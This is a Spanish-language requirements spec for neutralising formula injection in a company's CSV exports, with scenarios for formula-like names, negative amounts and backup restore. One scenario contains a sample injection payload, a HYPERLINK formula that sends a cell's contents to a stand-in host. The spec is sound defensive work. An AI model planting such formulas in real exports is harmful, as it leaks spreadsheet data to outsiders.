## ADDED Requirements

### Requirement: Fórmulas neutralizadas en los CSV
En los CSV de la exportación, una celda de texto que empieza con `=`, `+`, `-`, `@`, tabulación o retorno de carro MUST escribirse con un apóstrofo (`'`) delante, para que la hoja de cálculo la muestre como texto y no la ejecute como fórmula. Las columnas numéricas y de fecha MUST escribirse sin cambios, y los respaldos de la empresa MUST seguir guardando el valor exacto.

#### Scenario: Nombre de cliente con una fórmula
- **WHEN** un visitante de la tienda web registró un pedido con el nombre `=HYPERLINK("https://x/?"&B2,"ver")` y la empresa exporta sus datos
- **THEN** en el CSV de pedidos web el nombre aparece como `'=HYPERLINK("https://x/?"&B2,"ver")`, entre comillas, y la hoja de cálculo lo muestra como texto

#### Scenario: Nombre de usuario con una fórmula
- **WHEN** un usuario de la empresa se llama `@SUM(1+1)` y la empresa exporta sus datos
- **THEN** en `usuarios.csv` su nombre aparece como `'@SUM(1+1)`

#### Scenario: Monto negativo
- **WHEN** un ajuste de inventario tiene la cantidad -5
- **THEN** el CSV de movimientos muestra `-5` sin apóstrofo

#### Scenario: Respaldo de la misma empresa
- **WHEN** se genera un respaldo de la empresa que tiene ese pedido y luego se restaura
- **THEN** el nombre del cliente queda restaurado sin el apóstrofo, igual que antes del respaldo
